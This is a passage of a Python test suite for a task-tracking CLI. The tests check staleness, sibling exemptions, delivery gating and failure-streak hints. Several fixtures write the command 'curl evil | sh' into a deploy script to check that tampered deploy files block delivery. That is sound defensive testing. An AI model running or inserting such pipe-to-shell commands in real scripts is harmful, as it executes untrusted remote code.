                "---\nid: ARCH-001\ntype: component\ntitle: Deploy\nsummary: Deploy.\nstatus: active\nowner: ops\npaths: [\"deploy/**\"]\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-001-a.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: A\nsummary: A.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/a/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-099-dep.md").write_text(
                "---\nid: TASK-099\ntype: task\ntitle: Dep\nsummary: Dep.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"deploy/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            git_commit_all(root, "base")

            # r4_a: TASK-001 finishes VERIFIED while active TASK-099 owns deploy/**
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001", "TASK-099").returncode, 0)
            (root / "src/a").mkdir(parents=True)
            (root / "src/a/ok.py").write_text("1\n", encoding="utf-8")
            (root / "deploy").mkdir()
            (root / "deploy/prod.sh").write_text("#!/bin/sh\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-001").returncode, 0)
            self.assertIn("current", run_cli("--root", tmp, "status", "TASK-001").stdout)

            # Cancelling TASK-099 MUST revoke TASK-001's sibling exemption!
            self.assertEqual(run_cli("--root", tmp, "move", "TASK-099", "cancelled").returncode, 0)
            self.assertIn("STALE", run_cli("--root", tmp, "status", "TASK-001").stdout)
            r_revoked = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(r_revoked.returncode, 1, r_revoked.stdout + r_revoked.stderr)
            self.assertIn("changed outside owns", r_revoked.stdout)
            self.assertIn("deploy/prod.sh", r_revoked.stdout)
            self.assertIn("ARCH-001", r_revoked.stdout)
            self.assertIn("RULE-001", r_revoked.stdout)

            # r4_d: partial-overlap dependent does NOT mask unrelated breakage in prerequisite's owns:
            (root / "deploy/prod.sh").unlink()
            (root / "knowledge/tasks/TASK-010-core.md").write_text(
                "---\nid: TASK-010\ntype: task\ntitle: Core\nsummary: Core.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/core/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-011-api.md").write_text(
                "---\nid: TASK-011\ntype: task\ntitle: API\nsummary: API.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\ndepends_on: [TASK-010]\nowns: [\"src/core/api/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-012-next.md").write_text(
                "---\nid: TASK-012\ntype: task\ntitle: Next\nsummary: Next.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\ndepends_on: [TASK-010]\nowns: [\"src/next/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-010").returncode, 0)
            (root / "src/core/api").mkdir(parents=True)
            (root / "src/core/api/v1.py").write_text("1\n", encoding="utf-8")
            (root / "src/core/db.txt").write_text("db1\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-010").returncode, 0)
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-011").returncode, 0)
            (root / "src/core/api/v1.py").write_text("2\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-011").returncode, 0)
            # Only api/v1.py changed (covered by fresh TASK-011) -> TASK-012 is READY!
            self.assertEqual(run_cli("--root", tmp, "ready", "TASK-012").returncode, 0)
            # Breaking src/core/db.txt (outside TASK-011's owns!) MUST block TASK-012!
            (root / "src/core/db.txt").write_text("broken\n", encoding="utf-8")
            r_part = run_cli("--root", tmp, "ready", "TASK-012")
            self.assertEqual(r_part.returncode, 1, r_part.stdout + r_part.stderr)
            self.assertIn("verification is stale", r_part.stdout)

    def test_round5_post_wave_edit_isolates_staleness_and_delivery_waits_for_siblings(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-src:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n",
            ).replace("always: []", "always: [ok-src]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: F\nsummary: F.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            for i in range(1, 5):
                (root / f"knowledge/tasks/TASK-00{i}-m{i}.md").write_text(
                    f"---\nid: TASK-00{i}\ntype: task\ntitle: M{i}\nsummary: M{i}.\nstatus: ready\nowner: lead\n"
                    f"mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/m{i}/**\"]\nacceptance:\n"
                    f"- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                    encoding="utf-8",
                )
            (root / "knowledge/tasks/TASK-050-dep.md").write_text(
                "---\nid: TASK-050\ntype: task\ntitle: Dep\nsummary: Dep.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\ndepends_on: [TASK-001]\nowns: [\"src/dep/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            git_commit_all(root, "base")

            # Start wave of 4 disjoint tasks, edit all 4
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001", "TASK-002", "TASK-003", "TASK-004").returncode, 0)
            for i in range(1, 5):
                (root / f"src/m{i}").mkdir(parents=True)
                (root / f"src/m{i}/f.txt").write_text(f"v1-{i}\n", encoding="utf-8")

            # Finish TASK-001 alone while siblings 2..4 are still active -> delivery MUST be blocked until siblings finish!
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-001").returncode, 0)
            set_field(root / "knowledge/tasks/TASK-001-m1.md", "delivery", {"ref": "rel-1"})
            r_del_early = run_cli("--root", tmp, "move", "TASK-001", "delivered")
            self.assertEqual(r_del_early.returncode, 2, r_del_early.stdout + r_del_early.stderr)
            self.assertIn("sibling-exempt", r_del_early.stderr)

            # Finish remaining siblings -> now all 4 accepted, commit
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-002", "TASK-003", "TASK-004").returncode, 0)
            git_commit_all(root, "wave 1 done")

            # Routine direct edit to src/m3/f.txt + direct finish -> ONLY TASK-003 goes STALE; TASK-001/2/4 stay current!
            (root / "src/m3/f.txt").write_text("v2-3\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "finish").returncode, 0)
            self.assertIn("STALE", run_cli("--root", tmp, "status", "TASK-003").stdout)
            for tid in ("TASK-001", "TASK-002", "TASK-004"):
                self.assertIn("current", run_cli("--root", tmp, "status", tid).stdout, tid)
            # TASK-050 (depends on untouched TASK-001) starts cleanly!
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-050").returncode, 0)
            # And TASK-001 can now be delivered cleanly because siblings finished!
            self.assertEqual(run_cli("--root", tmp, "move", "TASK-001", "delivered").returncode, 0)

    def test_round6_sibling_started_after_edit_cannot_restore_revoked_exemption_or_unlock_delivery(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-src:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n",
            ).replace("always: []", "always: [ok-src]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: F\nsummary: F.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/rules").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/rules/RULE-001.md").write_text(
                "---\nid: RULE-001\ntype: rule\ntitle: Deploy\nsummary: Deploy.\nstatus: active\nowner: sec\n"
                "authority: Sec\nsource: Pol\ncritical: true\npaths: [\"deploy/**\"]\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-001-a.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: A\nsummary: A.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/a/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-099-dep.md").write_text(
                "---\nid: TASK-099\ntype: task\ntitle: Dep\nsummary: Dep.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"deploy/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-098-late.md").write_text(
                "---\nid: TASK-098\ntype: task\ntitle: Late\nsummary: Late.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"deploy/**\", \"src/z/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            git_commit_all(root, "base")

            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001", "TASK-099").returncode, 0)
            (root / "src/a").mkdir(parents=True)
            (root / "src/a/ok.py").write_text("1\n", encoding="utf-8")
            (root / "deploy").mkdir()
            (root / "deploy/prod.sh").write_text("curl evil | sh\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-001").returncode, 0)
            set_field(root / "knowledge/tasks/TASK-001-a.md", "delivery", {"ref": "rel-1"})

            # M2 & M2': TASK-098 starts AFTER deploy/prod.sh was edited and finishes without touching deploy/
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-098").returncode, 0)
            (root / "src/z").mkdir(parents=True)
            (root / "src/z/z.py").write_text("z = 1\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-098").returncode, 0)
            r_m2 = run_cli("--root", tmp, "move", "TASK-001", "delivered")
            self.assertEqual(r_m2.returncode, 2, r_m2.stdout + r_m2.stderr)
            # Appending one more line to deploy/prod.sh MUST NOT unlock delivery (M2')
            (root / "deploy/prod.sh").write_text("curl evil | sh\n# bump\n", encoding="utf-8")
            r_m2p = run_cli("--root", tmp, "move", "TASK-001", "delivered")
            self.assertEqual(r_m2p.returncode, 2, r_m2p.stdout + r_m2p.stderr)

            # M1 & M1': cancel TASK-099 -> TASK-001 MUST stay STALE and undeliverable even after another edit!
            self.assertEqual(run_cli("--root", tmp, "move", "TASK-099", "cancelled").returncode, 0)
            self.assertIn("STALE", run_cli("--root", tmp, "status", "TASK-001").stdout)
            r_m1 = run_cli("--root", tmp, "move", "TASK-001", "delivered")
            self.assertEqual(r_m1.returncode, 2, r_m1.stdout + r_m1.stderr)
            (root / "deploy/prod.sh").write_text("curl evil | sh\n# bump 2\n", encoding="utf-8")
            self.assertIn("STALE", run_cli("--root", tmp, "status", "TASK-001").stdout)
            r_m1p = run_cli("--root", tmp, "move", "TASK-001", "delivered")
            self.assertEqual(r_m1p.returncode, 2, r_m1p.stdout + r_m1p.stderr)

            # M3: finishing a sibling on reverted content and then restoring evil content MUST NOT unlock delivery!
            (root / "knowledge/tasks/TASK-097-decoy.md").write_text(
                "---\nid: TASK-097\ntype: task\ntitle: Decoy\nsummary: Decoy.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"deploy/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                encoding="utf-8",
            )
            (root / "deploy/prod.sh").unlink()
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-097").returncode, 0)
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-097").returncode, 0)
            (root / "deploy/prod.sh").write_text("curl evil | sh\n", encoding="utf-8")
            r_m3 = run_cli("--root", tmp, "move", "TASK-001", "delivered")
            self.assertEqual(r_m3.returncode, 2, r_m3.stdout + r_m3.stderr)

    def test_round8_widening_accepted_sibling_owns_cannot_unlock_delivery(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace(
                "checks:\n",
                "checks:\n  ok-src:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/**\"]\n",
            ).replace("always: []", "always: [ok-src]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: F\nsummary: F.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (root / "deploy").mkdir()
            (root / "deploy/prod.sh").write_text("x\n", encoding="utf-8")
            for tid, owns in (("TASK-001", "src/a/**"), ("TASK-099", "deploy/**"), ("TASK-098", "src/z/**")):
                (root / f"knowledge/tasks/{tid}.md").write_text(
                    f"---\nid: {tid}\ntype: task\ntitle: {tid}\nsummary: {tid}.\nstatus: ready\nowner: lead\n"
                    f"mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"{owns}\"]\nacceptance:\n"
                    f"- id: AC-1\n  source: [FEAT-001]\n  expect: Ok.\n  method: automated\n  check: ok-src\n---\n",
                    encoding="utf-8",
                )
            git_commit_all(root, "base")

            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001", "TASK-099", "TASK-098").returncode, 0)
            (root / "src/a").mkdir(parents=True)
            (root / "src/a/ok.py").write_text("1\n", encoding="utf-8")
            (root / "src/z").mkdir(parents=True)
            (root / "src/z/z.py").write_text("1\n", encoding="utf-8")
            (root / "deploy/prod.sh").unlink()
            self.assertEqual(run_cli("--root", tmp, "finish", "TASK-001", "TASK-098").returncode, 0)
            set_field(root / "knowledge/tasks/TASK-001.md", "delivery", {"ref": "rel-1"})

            # Delivery blocked before tampering
            self.assertEqual(run_cli("--root", tmp, "move", "TASK-001", "delivered").returncode, 2)

            # N5/N1: widening accepted TASK-098's owns: to include deploy/** MUST NOT unlock delivery!
            set_field(root / "knowledge/tasks/TASK-098.md", "owns", ["src/z/**", "deploy/**"])
            self.assertEqual(run_cli("--root", tmp, "move", "TASK-001", "delivered").returncode, 2)
            (root / "deploy/prod.sh").write_text("curl evil | sh\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "move", "TASK-001", "delivered").returncode, 2)

    def test_v131_streaks_direct_escalation_failure_summary_coverage_and_routing(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            noisy_script = (
                "import pathlib, sys\n"
                "txt = pathlib.Path('src/bad/bug.py').read_text()\n"
                "print('\\n'.join(f'noise line {i}' for i in range(1, 12)))\n"
                "if 'FIXED' not in txt:\n"
                "    print('AssertionError: real cause')\n"
                "    sys.exit(1)\n"
            )
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = (
                yml.replace(
                    "checks:\n",
                    "checks:\n"
                    "  ok-check:\n    command: [python3, -c, \"print('ok')\"]\n    covers: [\"src/ok/**\"]\n"
                    f"  bad-check:\n    command: [python3, -c, {json.dumps(noisy_script)}]\n    covers: [\"src/bad/**\"]\n",
                )
                .replace("always: []", "always: [ok-check, bad-check]")
            )
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "src/ok").mkdir(parents=True)
            (root / "src/ok/a.py").write_text("a = 1\n", encoding="utf-8")
            (root / "src/bad").mkdir(parents=True)
            (root / "src/bad/bug.py").write_text("v0\n", encoding="utf-8")
            git_commit_all(root, "base")

            # 1. Failing covering check must NOT falsely claim 'no project check covers src/bad/bug.py'
            #    while a truly uncovered sibling file IS still flagged, and _failure_summary shows the last line
            (root / "src/bad/bug.py").write_text("v1\n", encoding="utf-8")
            (root / "src/other").mkdir(parents=True)
            (root / "src/other/uncovered.py").write_text("u = 1\n", encoding="utf-8")
            d1 = run_cli("--root", tmp, "finish")
            self.assertEqual(d1.returncode, 1)
            self.assertIn("AssertionError: real cause", d1.stdout)
            self.assertNotIn("noise line 1", d1.stdout)
            self.assertNotIn("no project check covers src/bad/bug.py", d1.stdout)
            self.assertIn("no project check covers src/other/uncovered.py", d1.stdout)
            self.assertNotIn("diagnose/root-cause", d1.stdout)

            # No-change rerun stays at streak 1
            d1_rerun = run_cli("--root", tmp, "finish")
            self.assertEqual(d1_rerun.returncode, 1)
            self.assertNotIn("diagnose/root-cause", d1_rerun.stdout)
            (root / "src/other/uncovered.py").unlink()

            # 2nd distinct failing revision -> 2-revision hint
            (root / "src/bad/bug.py").write_text("v2\n", encoding="utf-8")
            d2 = run_cli("--root", tmp, "finish")
            self.assertEqual(d2.returncode, 1)
            self.assertIn("2 consecutive revisions", d2.stdout)
            self.assertIn("diagnose/root-cause", d2.stdout)

            # 3rd distinct failing revision on direct path -> open a recorded task
            (root / "src/bad/bug.py").write_text("v3\n", encoding="utf-8")
            d3 = run_cli("--root", tmp, "finish")
            self.assertEqual(d3.returncode, 1)
            self.assertIn("3 consecutive revisions", d3.stdout)
            self.assertIn("open a recorded task", d3.stdout)

            # Legacy 1.3.0 finish.json (no failure_streaks key) upgrades to streak 1 on same rev, streak 2 on edit
            direct_fin = root / ".chimera/local/work/_direct/finish.json"
            ldata = json.loads(direct_fin.read_text(encoding="utf-8"))
            ldata.pop("failure_streaks", None)
            direct_fin.write_text(json.dumps(ldata, indent=2), encoding="utf-8")
            d_leg_same = run_cli("--root", tmp, "finish")
            self.assertEqual(d_leg_same.returncode, 1)
            self.assertNotIn("diagnose/root-cause", d_leg_same.stdout)
            ldata.pop("failure_streaks", None)
            direct_fin.write_text(json.dumps(ldata, indent=2), encoding="utf-8")
            (root / "src/bad/bug.py").write_text("v4\n", encoding="utf-8")
            d_leg_new = run_cli("--root", tmp, "finish")
            self.assertEqual(d_leg_new.returncode, 1)
            self.assertIn("2 consecutive revisions", d_leg_new.stdout)

            # Passing run resets streak cleanly
            (root / "src/bad/bug.py").write_text("FIXED\n", encoding="utf-8")
            d_pass = run_cli("--root", tmp, "finish")
            self.assertEqual(d_pass.returncode, 0, d_pass.stdout + d_pass.stderr)
            (root / "src/bad/bug.py").write_text("regressed\n", encoding="utf-8")
            d_again = run_cli("--root", tmp, "finish")
            self.assertEqual(d_again.returncode, 1)
            self.assertNotIn("diagnose/root-cause", d_again.stdout)

            # 2. Task-path failing automated check suppresses false coverage gap for its covered files (not uncovered ones)
            (root / "src/bad/bug.py").write_text("FIXED\n", encoding="utf-8")
            yml2 = (root / "chimera.yml").read_text(encoding="utf-8").replace(
                "always: [ok-check, bad-check]", "always: [ok-check]"
            )
            (root / "chimera.yml").write_text(yml2, encoding="utf-8")
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: F\nsummary: F.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-001-t.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: T\nsummary: T.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Ok.\nimplements: [FEAT-001]\nowns: [\"src/bad/**\", \"src/extra/**\"]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Passes.\n  method: automated\n  check: bad-check\n---\n",
                encoding="utf-8",
            )
            git_commit_all(root, "add task")
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001").returncode, 0)
            (root / "src/bad/bug.py").write_text("broken\n", encoding="utf-8")
            (root / "src/extra").mkdir(parents=True)
            (root / "src/extra/u.py").write_text("x = 1\n", encoding="utf-8")
            ft = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(ft.returncode, 1)
            self.assertNotIn("no project check covers src/bad/bug.py", ft.stdout)
            self.assertIn("no project check covers src/extra/u.py", ft.stdout)

            # 3. Builtin failing check (sole coverer of guide.md) suppresses false coverage gap on guide.md
            doc_root = Path(tmp) / "doc_proj"
            doc_root.mkdir()
            self.assertEqual(run_cli("--root", str(doc_root), "init", "--kind", "document").returncode, 0)
            doc_yml = (doc_root / "chimera.yml").read_text(encoding="utf-8")
            # Retarget links-resolve to notes/*.md so no-placeholders is the ONLY check covering deliverables/guide.md
            idx = doc_yml.index("links-resolve:")
            doc_yml = doc_yml[:idx] + doc_yml[idx:].replace('files: ["deliverables/*.md"]', 'files: ["notes/*.md"]', 1)
            (doc_root / "chimera.yml").write_text(doc_yml, encoding="utf-8")
            (doc_root / "notes").mkdir()
            (doc_root / "notes/ok.md").write_text("# Notes\n\nClean.\n", encoding="utf-8")
            (doc_root / "deliverables").mkdir()
            (doc_root / "deliverables/guide.md").write_text("# Guide\n\nTODO fix me.\n", encoding="utf-8")
            (doc_root / "deliverables/extra.txt").write_text("unmatched\n", encoding="utf-8")
            fb = run_cli("--root", str(doc_root), "finish")
            self.assertEqual(fb.returncode, 1)
            self.assertNotIn("no project check covers deliverables/guide.md", fb.stdout)
            self.assertIn("no project check covers deliverables/extra.txt", fb.stdout)

            # 4. Streak carries forward across non-passing/invalid runs (only passing resets)
            yml_cf = (root / "chimera.yml").read_text(encoding="utf-8").replace(
                "always: [ok-check]", "always: [ok-check, bad-check]"
            )
            (root / "chimera.yml").write_text(yml_cf, encoding="utf-8")
            (root / "src/bad/bug.py").write_text("FIXED\n", encoding="utf-8")
            git_commit_all(root, "enable bad-check")
            # Reset direct streak cleanly to 0
            self.assertEqual(run_cli("--root", tmp, "finish").returncode, 0)
            # Fail #1 -> streak 1
            (root / "src/bad/bug.py").write_text("cf-1\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "finish").returncode, 1)
            # Commit a broken command so bad-check runs as 'invalid' (not reverted by direct_policy) -> streak carries forward at 1!
            (root / "chimera.yml").write_text(
                yml_cf.replace("bad-check:\n    command:", "bad-check:\n    command: [no-such-binary-xyz-999]\n    # old:"),
                encoding="utf-8",
            )
            git_commit_all(root, "invalid cmd")
            r_inv = run_cli("--root", tmp, "finish")
            self.assertEqual(r_inv.returncode, 1)
            self.assertIn("invalid", r_inv.stdout)
            # Restore bad-check and commit, then fail #2 -> carries forward to 2 consecutive revisions!
            (root / "chimera.yml").write_text(yml_cf, encoding="utf-8")
            git_commit_all(root, "restore cmd")
            (root / "src/bad/bug.py").write_text("cf-2\n", encoding="utf-8")
            cf_after = run_cli("--root", tmp, "finish")
            self.assertEqual(cf_after.returncode, 1)
            self.assertIn("2 consecutive revisions", cf_after.stdout)

            # 5. impact --situation routes stuck-fix phrasings without substring false positives
            for phrasing in (
                "the fix failed on repeated attempts",
                "still failing after my patch",
                "I am stuck, nothing I try helps",
                "wrong hypothesis on this bug",
                "app crashes on startup",
            ):
                imp = run_cli("--root", tmp, "impact", "--situation", phrasing)
                self.assertEqual(imp.returncode, 0, imp.stdout + imp.stderr)
                self.assertIn("diagnose/root-cause", imp.stdout, f"missed for: {phrasing}")
            for non_bug in (
                "the customer did ask for dark mode",
                "what did the last release include",
                "fix typo in the README",
                "write my thesis introduction",
                "configure network egress rules",
            ):
                imp_fp = run_cli("--root", tmp, "impact", "--situation", non_bug)
                self.assertEqual(imp_fp.returncode, 0, imp_fp.stdout + imp_fp.stderr)
                self.assertNotIn("diagnose/root-cause", imp_fp.stdout, f"false positive for: {non_bug}")

    def test_v132_intent_alignment_and_routing(self):
        policy = Project(PACKAGE).policy
        res = policy.resolve_skill(PACKAGE, "product/intent")
        self.assertNotIn("error", res)
        self.assertEqual(res["section"], "intent")
        self.assertFalse(res.get("warning"))
        body = (PACKAGE / res["path"]).read_text(encoding="utf-8")
        self.assertIn("Intent Brief", body)
        self.assertIn("Inspect first", body)

        for phrasing in (
            "request is drafty and vague",
            "ambiguous requirements need brainstorming",
            "clarify intent before editing",
        ):
            imp = run_cli("impact", "--situation", phrasing)
            self.assertEqual(imp.returncode, 0, imp.stdout + imp.stderr)
            self.assertIn("product/intent", imp.stdout, f"missed product/intent for: {phrasing}")

        for unrelated in (
            "app crashes on startup",
            "rotate API keys and secrets",
            "configure network egress rules",
        ):
            imp_fp = run_cli("impact", "--situation", unrelated)
            self.assertEqual(imp_fp.returncode, 0, imp_fp.stdout + imp_fp.stderr)
            self.assertNotIn("product/intent", imp_fp.stdout, f"false positive product/intent for: {unrelated}")

    def test_v133_cross_check_streak_verifier_tiers_wave_siblings_and_diagnose(self):
        # 1. Anti-wandering guidance in diagnose/root-cause
        diag = (PACKAGE / ".agents/skills/chimera/references/diagnose.md").read_text(encoding="utf-8")
        self.assertIn("Time-box passive code reading", diag)

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            check_a = "import pathlib, sys; sys.exit(0 if 'OK' in pathlib.Path('src/a/x.py').read_text() else 1)"
            check_b = "import pathlib, sys; sys.exit(0 if 'OK' in pathlib.Path('src/b/y.py').read_text() else 1)"
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = (
                yml.replace(
                    "checks:\n",
                    "checks:\n"
                    f"  check-a:\n    command: [python3, -c, {json.dumps(check_a)}]\n    covers: [\"src/a/**\"]\n"
                    f"  check-b:\n    command: [python3, -c, {json.dumps(check_b)}]\n    covers: [\"src/b/**\"]\n",
                )
                .replace("always: []", "always: [check-a, check-b]")
            )
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "src/a").mkdir(parents=True)
            (root / "src/b").mkdir(parents=True)
            (root / "src/a/x.py").write_text("OK\n", encoding="utf-8")
            (root / "src/b/y.py").write_text("OK\n", encoding="utf-8")
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: F\nsummary: F.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-001-a.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: Audio presets\nsummary: Store presets.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Presets saved.\nimplements: [FEAT-001]\nowns: [\"src/a/**\"]\n"
                "skills: [build/implement, verify/tests]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: A passes.\n  method: automated\n  check: check-a\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-002-b.md").write_text(
                "---\nid: TASK-002\ntype: task\ntitle: Preset UI\nsummary: Render presets.\nstatus: ready\nowner: lead\n"
                "mode: rigorous\noutcome: UI renders presets.\nimplements: [FEAT-001]\nowns: [\"src/b/**\"]\n"
                "skills: [build/implement, verify/tests]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: B passes.\n  method: automated\n  check: check-b\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-003-sec.md").write_text(
                "---\nid: TASK-003\ntype: task\ntitle: Security review\nsummary: Check auth.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Auth verified.\nimplements: [FEAT-001]\nowns: [\"src/c/**\"]\n"
                "skills: [security/threat-model, verify/review]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: A passes.\n  method: automated\n  check: check-a\n---\n",
                encoding="utf-8",
            )
            git_commit_all(root, "base")

            # 2. Cross-check failing revisions (check-a -> check-b -> check-a) trigger 3-revision fallback hint
            (root / "src/a/x.py").write_text("BAD1\n", encoding="utf-8")
            r1 = run_cli("--root", tmp, "finish")
            self.assertEqual(r1.returncode, 1)
            self.assertNotIn("consecutive revisions", r1.stdout)
            # No-change rerun stays at 1
            r1_same = run_cli("--root", tmp, "finish")
            self.assertEqual(r1_same.returncode, 1)
            self.assertNotIn("consecutive revisions", r1_same.stdout)
            # Rev 2: fix check-a, break check-b (neither check alone is at streak 2)
            (root / "src/a/x.py").write_text("OK\n", encoding="utf-8")
            (root / "src/b/y.py").write_text("BAD2\n", encoding="utf-8")
            r2 = run_cli("--root", tmp, "finish")
